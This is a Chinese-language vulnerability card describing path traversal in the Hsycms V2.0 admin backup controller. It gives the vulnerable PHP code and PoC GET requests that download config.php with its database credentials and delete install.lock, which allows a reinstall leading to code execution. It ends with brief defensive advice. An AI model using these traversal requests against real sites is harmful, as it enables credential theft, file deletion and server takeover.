---
id: web-generic-file-inclusion-hsycms-database-name-downloadsql-delsql-traversal
title: Hsycms 后台 Database 控制器 name 拼 $this->root.$name：downloadsql 任意文件下载（读 config.php）+ delsql unlink 任意文件删除（删 install.lock 重装）
type: scenario
domain: web
path: web/generic/file-inclusion
technique: hsycms-database-endpoint-name-traversal-download-delete
tags:
- php
- thinkphp
- cms
- file-read
- file-delete
- traversal
- code-audit
- reinstall
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1293
  verified_at: '2026-12-15T06:40:17+08:00'
  notes: 已对照原文及图12-15核对：downloadsql readfile 下载 config.php（图13）、delsql unlink 删 install.lock 返回删除成功（图15）与原文一致；dedup new；path web/generic/file-inclusion、domain=web；无赛事名；无 sources。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-hsycms-database-name-downloadsql-delsql-traversal/
draft: false
kb_aliases:
- Hsycms 任意文件下载
- Hsycms 任意文件删除
- downloadsql 下载 config.php
- delsql 删除 install.lock
- Database.php name 参数
- 删安装锁重装
---

## 一句话结论

Hsycms V2.0 后台 `app/hsycms/controller/Database.php`（备份管理）直接拿 `input('name')` 拼 `$this->root.$name`：`downloadsql()` 对 `file_exists($file)` 的文件 `readfile()` 输出（`Content-Disposition: attachment`），`delsql()` 对同一拼接结果 `unlink()`；都无任何穿越过滤 → 后台登录后可 `?name=/../../app/config.php` 下载配置文件（含数据库账号密码/后台配置），`?name=../../app/install/data/install.lock` 删除安装锁，为"重装写配置 getshell"铺路。

## 原理

- 两个方法同源（app/hsycms/controller/Database.php）：
  ```php
  public function downloadsql(){
      $name = input('name');
      $file = $this->root.$name;
      if ( file_exists($file) ){
          header('Content-Description: File Transfer');
          header('Content-Type: application/octet-stream');
          header("Content-Disposition: attachment; filename=".basename($file));
          ...
          readfile($file);
          exit;
      }
  }
  public function delsql(){
      $name = input('name');
      unlink($this->root.$name);
      return json(['status'=>'y','info'=>'删除成功']);
  }
  ```
  `$this->root` 是站点根目录/备份目录前缀，`name` 不过滤 → `../` 穿越。
- **下载**：`name=/../../app/config.php`（以 `/` 开头多跳一级，截图里 Firefox 弹出下载 `config.php` 8.8 KB）——拿到数据库连接信息，可进一步连库/找其它弱口令。
- **删除**：`name=../../app/install/data/install.lock` → 返回 `{"status":"y","info":"删除成功"}`，安装锁被删后安装向导 `/index.php/install/index` 重新可走 → 重装写 database.php getshell（见关联卡）。
- 两者都在后台 `hsycms` 模块（需管理员登录态）；路由为 ThinkPHP 默认 PATHINFO 风格：`/index.php/hsycms/database/downloadsql`。

## 触发条件

- 目标 Hsycms V2.0，后台管理员已登录（或用其它漏洞拿到后台）。
- 控制器 Database 可访问（后台菜单的备份/数据库管理）。
- 文件路径可控（`name` 参数）；PHP 有 readfile/unlink 权限。

## 利用步骤

1. 登录后台，进入数据库/备份管理，抓请求确认存在 `downloadsql` / `delsql` 接口与 `name` 参数。
2. 下载：`GET /index.php/hsycms/database/downloadsql/?name=/../../app/config.php` → 浏览器收到 config.php（含数据库配置/密钥）。
3. 删除：`GET /index.php/hsycms/database/delsql/?name=../../app/install/data/install.lock` → 响应 `{"status":"y","info":"删除成功"}`。
4. 删除后访问 `/index.php/install/index` 走重装流程 → 在配置提交时注入 PHP（详见重装写配置 getshell 卡）。

## PoC

```
GET /index.php/hsycms/database/downloadsql/?name=/../../app/config.php HTTP/1.1
Host: target

GET /index.php/hsycms/database/delsql/?name=../../app/install/data/install.lock HTTP/1.1
Host: target
```

```
响应: {"status":"y","info":"删除成功"}
```

## 变体与关联

- 任意文件删除 → 删 `install.lock` → 重装写配置 getshell：见同站 install write_config 卡与 KB 中 CMS 重装 install-lock 相关卡。
- 同类 ThinkPHP 文件操作端点穿越：`web-php-framework-thinkphp-file-op-endpoints-chain-traversal`。
- 类似"后台备份下载/删除 name 参数穿越"于其它 CMS（bosscms/baijiacms 等）已有卡。

## 检测与防御

- `input('name')` 强校验（basename/白名单文件名）、禁止 `..`/绝对路径；不要用用户输入拼路径。
- 后台备份接口做权限与 CSRF 校验；install.lock 权限保护；安装目录安装后删除。
- 审计：搜 `unlink(`、`readfile(`、`file_exists(` 结合 `input(`/`$this->root` 等拼接。
